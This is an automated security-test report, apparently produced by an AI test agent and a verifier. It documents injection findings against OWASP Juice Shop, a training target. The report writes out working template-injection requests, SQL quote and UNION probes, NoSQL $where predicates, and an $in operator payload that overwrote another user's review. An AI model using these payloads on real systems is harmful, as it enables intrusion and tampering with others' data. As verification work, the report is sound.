- ✓ **All steps:** baseline input, steps 43, 53: 302; baseline input, read with /profile, steps 44, 54: 200; true condition, steps 45, 49, 55, 59: 302, the same answer; true condition, read with /profile, steps 46, 50, 56, 60: its result returned; false condition, steps 47, 51, 57, 61: 302, the same answer; false condition, read with /profile, steps 48, 52, 58, 62: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5112 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5110 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5112 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5110 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 200, 5115 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| 20 | `GET /profile` | account-1 | 200, 5113 bytes |
| 21 | `POST /profile` | account-1 | 302, 30 bytes |
| 22 | `GET /profile` | account-1 | 500, 1044 bytes |
| 23 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-035-input-compiled-as-template-source-http-1.png](evidence/T-035-input-compiled-as-template-source-http-1.png)

![Evidence image evidence/T-035-input-compiled-as-template-source-http-2.png](evidence/T-035-input-compiled-as-template-source-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 53, 54, 55, 56, 57, 58, 59, 60, 61, 62.

```text
Test agent's account: Attacker sets their own username to a #{...} expression; the server evaluates it with eval() and displays the arithmetic result instead of literal text, proving class/code injection via CWE-1336.
```

**Normal request · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to plain baseline value
```

```http
POST /profile HTTP/1.1

marker=vrfe6c34bd9&username=plainuser

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 44** · `GET /profile` as account-1 → 200, 5108 bytes

```text
Test agent: Baseline profile read shows no numeric injection result
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{ 3818*3050 }
```

```http
POST /profile HTTP/1.1

marker=vrfe6c34bd9&username=#{ 3818*3050 }

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5111 bytes

```text
Test agent: Profile page shows evaluated product 11644900
Verifier's observation: its result returned
⟦11644900⟧: evaluated product of attacker-supplied expression
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11644900⟧</p>
```

**Control · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{ 3818+3050 } (false/negative variant)
```

```http
POST /profile HTTP/1.1

marker=vrfe6c34bd9&username=#{ 3818+3050 }

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 48** · `GET /profile` as account-1 → 200, 5107 bytes

```text
Test agent: Profile page shows evaluated sum 6868, confirming the expression engine ran different code
Verifier's observation: its result returned
⟦6868⟧: evaluated sum, different expression yields different literal result
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦6868⟧</p>
```

**Attack · step 49** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second pair: set username to #{ 3818*3051 }
```

```http
POST /profile HTTP/1.1

marker=vrfe6c34bd9&username=#{ 3818*3051 }

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 50** · `GET /profile` as account-1 → 200, 5111 bytes

```text
Test agent: Profile page shows evaluated product 11648718
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">11648718</p>
```

**Control · step 51** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second pair false variant: #{ 3818+3051 }
```

```http
POST /profile HTTP/1.1

marker=vrfe6c34bd9&username=#{ 3818+3051 }

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 52** · `GET /profile` as account-1 → 200, 5107 bytes

```text
Test agent: Profile page shows evaluated sum 6869, consistent repeat of the effect
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">6869</p>
```

**Normal request · step 53** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfe6c34bd9⟧&username=⟦plainuser⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 54** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5108 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+3818*3050+}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfe6c34bd9⟧&username=⟦%23%7B+3818%2A3050+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5111 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5108 → 5111 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11644900⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+3818+3050+}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfe6c34bd9⟧&username=⟦%23%7B+3818%2B3050+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5107 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5108 → 5107 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦6868⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 59** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+3818*3051+}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfe6c34bd9⟧&username=⟦%23%7B+3818%2A3051+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5111 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5108 → 5111 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11648718⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 61** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+3818+3051+}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfe6c34bd9⟧&username=⟦%23%7B+3818%2B3051+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 62** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5107 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5108 → 5107 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦6869⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5108 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5111 B · 200, 5107 B

the agent said: "Username value is passed to eval() when wrapped as #{...}, so sending an arithmetic expression should execute server-side code evaluation instead of being treated as literal text, proving CWE-1336 class injection."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-035-exchanges.json`, `evidence/T-035-poc.har`, `evidence/T-035-input-compiled-as-template-source-http-1.png`, `evidence/T-035-input-compiled-as-template-source-http-2.png` · [test details](#details-t-035)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-007"></a>
<details>
<summary>T-007 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 18
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into a single-quoted LIKE clause, so closing the quote and appending a
    UNION SELECT changes the query and returns a marker value in the product JSON.
- step: 22
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Experiment without proof: the controls stopped at step 20, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
Experiment proof held: steps 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-007 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 17
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a raw SQL LIKE query; a UNION SELECT payload closing
    the string/parens can append arbitrary SELECT output to the JSON product list, proving SQL injection via a returned
    marker.
- step: 21
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a raw SQL LIKE query; a UNION SELECT payload closing
    the string/parens can append arbitrary SELECT output to the JSON product list, proving SQL injection via a returned
    marker.
- step: 25
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a raw SQL LIKE query; a UNION SELECT payload closing
    the string/parens can append arbitrary SELECT output to the JSON product list, proving SQL injection via a returned
    marker.
- step: 29
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a raw SQL LIKE query; a UNION SELECT payload closing
    the string/parens can append arbitrary SELECT output to the JSON product list, proving SQL injection via a returned
    marker.
- step: 33
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a raw SQL LIKE query; a UNION SELECT payload closing
    the string/parens can append arbitrary SELECT output to the JSON product list, proving SQL injection via a returned
    marker.
- step: 37
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a raw SQL LIKE query; a UNION SELECT payload closing
    the string/parens can append arbitrary SELECT output to the JSON product list, proving SQL injection via a returned
    marker.
```

**Test agent's explanation** (not proof)

```text
The q parameter is concatenated unescaped into a raw SQL statement. The Verifier's control-character probe confirmed this: a single-quote breaking the string syntax reliably produced a SQLITE engine error (500) while its balanced/escaped counterpart (two quotes) produced a normal 200 response, across two repeated trials. Double-quote and backtick controls (which are not special to this SQL dialect) showed no such split, consistent with the sink being a single-quoted SQL string context as the source shows (routes/search.ts:23). This behavioural difference, tied directly to the SQL metacharacter, demonstrates the injection primitive described in the finding (unauthenticated SQL injection via q). Attempts to further prove data exfiltration via a UNION SELECT marker failed only because the correct column count for the Products table could not be determined within the tested set (8-13); this doesn't undermine the confirmed injection primitive itself, which proof_ready reported as holding.
```

**Other observations** (not verified)

```text
UNION SELECT column-count guesses from 8 to 13 all failed with 'SELECTs to the left and right of UNION do not have the same number of result columns', so exact data exfiltration via UNION was not demonstrated within budget, though the underlying SQL injection is confirmed via the error-based control difference.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-007: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the email JSON field of POST /rest/user/login demonstrates SQL injection: a single unbalanced quote caused a backend SQL engine error (500, engine_error=true) in both trials (steps 3,9), while the balanced counterpart with two quotes parsed without error (401, engine_error=false) in both trials (steps 4,10). Double-quote and backtick controls, which are not the SQL string delimiter in this raw-concatenated query, showed no difference (401/401) confirming the break is specific to the single-quote SQL literal terminator matching the vulnerable sink at routes/login.ts:34. This matches the finding's described mechanism: unsanitized req.body.email interpolated into a raw SQL query, where a quote breaks out of the string literal.
```

**Other observations** (not verified)

```text
Admin-provided auth_artifact login-bypass proof request was refused by the tool because no auth_checks protected resource was declared in scope for this run; the confirmed verdict instead rests on the engine-error control-character probe showing the SQL break/balance asymmetry.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-006 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-006: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no screenshot was cleared: its page text held a credential value or marker-file content, or could not be read).
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/:id/reviews
  hypothesis: The id path parameter is concatenated unsanitized into a $where JS predicate, so injecting a boolean
    tail changes which reviews are returned (container presence/emptiness).
- step: 7
  path: /rest/products/:id/reviews
  hypothesis: id is concatenated directly (no quoting) into the $where JS expression 'this.product == ' + id, so
    a numeric-style boolean tail without quote-breaking should form valid JS and change which reviews are returned.
```

**Test agent's explanation** (not proof)

```text
The product review lookup concatenates the id path parameter directly into a MongoDB $where JavaScript expression without sanitization. Boolean injection controls confirm this: baseline id=1 returns 395 bytes (reviews present). Injecting a true predicate (1 && (569388===569388)) also returns 395 bytes, while a false predicate (1 && (569388===577177)) returns only 30 bytes (empty review list). This held consistently across two repeated rounds of true/false pairs with two different predicate constructions (=== and !==), proving the attacker-controlled id reaches and alters the $where JS expression's boolean outcome, confirming the $where injection (CWE-943).
```

**Other observations** (not verified)

```text
Truncation to 40 chars did not prevent short boolean predicates; the quote-breaking variant caused a 500 syntax error, but unquoted numeric-style predicates worked, matching the challenge-disabled Number()-adjacent path behavior.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-033 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-033: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/track-order/:id
  hypothesis: The :id param is concatenated unsanitized into a $where JS predicate; injecting a true/false sub-predicate
    will change whether any order record is returned.
```

**Test agent's explanation** (not proof)

```text
The sink builds a $where predicate as this.orderId === '<id>'. With the && join required by the tool, no injected predicate can override the preceding false equality clause (no record has orderId equal to our test string), so true and false controls cannot produce a behavioural difference: both returned the synthetic fallback echo (result.data[0]={orderId:id}) of identical length 92, confirmed twice (steps 6-14). An OR-based template that could break out of the quoted string and bypass the equality clause entirely was attempted (step 19) but refused by the tooling, which requires && joining only. Without that bypass, the truncation-only path (observed: quotes/spaces passed through unescaped, consistent with challenge-enabled truncation per source line 15) could not be shown to leak other users' orders; account-1's own requests never returned admin-1's real orderIds (step 17 shows those exist but were never retrieved). Evidence is insufficient to confirm or rule out the predicate injection within the available tooling and budget.
```

**Other observations** (not verified)

```text
Injected quotes/operators were reflected unmodified in the orderId echo, indicating the truncation-only (challenge-enabled) code path is active rather than the character-stripping path.
All true/false control responses had identical length (92) and returned only the synthetic fallback record echoing the submitted id, not a differentiated record set.
admin-1 has real orders with known orderIds (step 17) that were never retrieved by account-1 under any tested predicate.
The tool's js_predicate_template only accepts && composition, which cannot overcome the fixed `this.orderId === '<id>'` equality clause to demonstrate full predicate bypass.
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the selected text is part of a sent value, so its presence may be an echo
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). Injected true-predicate payload with && template returned only the echoed fallback orderId (length 92), identical in structure to the false-predicate control, establishing that the && template cannot distinguish true from false injected predicates because the preceding equality clause is always false.
QA interpretation from review 1. Step 17 (open). admin-1's order-history reveals real orderIds that could be used as a concrete target for a working OR-based injection test, but this was not attempted, leaving the actual cross-user disclosure claim unverified.
QA interpretation from review 2. Step 6 (observed). Quotes and operators in the id param pass through unescaped into the response echo, confirming the truncation-only path (no character stripping) is active and the value reaches the $where sink unsanitized.
QA interpretation from review 2. Step 19 (open). The tooling explicitly refused an OR-based template needed to bypass the preceding equality clause, forcing && only; this is a genuine tool-side constraint (not tester choice) that prevents demonstrating cross-tenant order disclosure, since && can never widen the result set beyond records matching the literal id prefix.
QA interpretation from review 2. Step 17 (observed). admin-1 has real orders with known orderIds, establishing a concrete target for cross-tenant disclosure, but no successful technique to retrieve them via account-1's track-order requests was available given the && constraint.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 10
  path: /rest/products/reviews
  hypothesis: A NoSQL operator object as id in PATCH /rest/products/reviews matches and overwrites foreign reviews,
    unlike a non-matching literal id.
- step: 33
  path: /rest/products/reviews
  hypothesis: A NoSQL operator object matching a real foreign review's _id (admin's review on product 1) lets account-1
    overwrite it, unlike a non-matching literal id.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the selected text is part of a sent value, so its presence may be an echo. Agent's claim: The PATCH write responses themselves (not the GET echo) show the injection's effect: baseline and the $in operator matching admin's real review _id ('rd8Y3S9yTHWkvATpw') both return a 281/290-byte body (the updated document, modified count 1), while the $in on a non-existent id returns only a 41-byte body (modified:0, no match). The $nin-paired controls repeat this split twice. Since account-1 is not the author of that review, and the route performs no ownership check, this proves account-1 can overwrite another user's review by supplying a NoSQL operator object as id, confirming CWE-943 at routes/updateProductReviews.ts:18.
```

**Other observations** (not verified)

```text
The write response body length (modified-document echo vs modified:0) is a stronger, non-echoed observation than the originally selected text field, and consistently splits true/false controls across both pairs and both repetitions.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the controls stopped at step 6, where control 'break $regex #1' got HTTP 500: the template does not form a valid statement there
Experiment without proof: the selected text is part of a sent value, so its presence may be an echo
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). Baseline GET shows two real reviews on product 1 with concrete _id values that the test's positive controls never referenced.
QA interpretation from review 1. Step 10 (open). The declared boolean operator_challenge used only non-existent literal ids in both true and false controls, so whether the filter bypass actually overwrites a foreign review remains untested.
QA interpretation from review 2. Step 34 (observed). PATCH with literal id=rd8Y3S9yTHWkvATpw (admin's real review) by account-1 returns modified:1 and updates the message while author remains admin@juice-sh.op, establishing the write reaches a foreign review.
QA interpretation from review 2. Step 36 (observed). PATCH with operator id={"$in":["rd8Y3S9yTHWkvATpw"]} by account-1 returns modified:1 with the same admin-authored record updated, while the non-existent-id control (step 38) returns modified:0, showing the operator predicate matches and overwrites a foreign review account-1 does not own.
QA interpretation from review 2. Step 54 (open). The automated proof-check rejects the step 33-53 experiment as 'missing' due to a generic echo concern, leaving open whether a corrected observation pointer (author field or modified count in the write response, not GET echo text) would satisfy the proof contract.

Steps 34-53: account-1 sends PATCH id={"$in":["rd8Y3S9yTHWkvATpw"]} and the write response returns modified:1 with updated record carrying author:"admin@juice-sh.op" (never supplied by account-1, so not an echo of sent input), vs modified:0 for a non-existent decoy id, consistent across $nin pairing. This is non-echo evidence the operator matched and overwrote a foreign review, yet the recorded proof-check still reports 'missing' citing echo concerns that apply to GET-body text, not the author field in the PATCH response.
Follow-up question: Can the observation be corrected (e.g. via revise_observation pointing at the 'author' field or modified count of the PATCH write response rather than the GET echo) so steps 34-53 are credited as non-echo confirmation, without resending requests?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 11
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unsanitized into findOne/update filters; sending an object like {"$ne":-1} matches
    an arbitrary review instead of requiring an exact _id match, while a nonexistent id yields a 'Not found' error.
- step: 15
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unsanitized into findOne/update filters; sending {"$in":[...]} matches the targeted
    review the same as a plain id, proving operator injection is accepted as a query, using an unliked review id
    to avoid the already-liked state from the prior baseline.
- step: 22
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unsanitized into findOne/update filters; sending {"$in":[...]} matches the targeted
    review the same as a plain id, proving operator injection is accepted as a query, using account-2 which has
    not yet liked this review.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'true #1' was refused (HTTP 403)
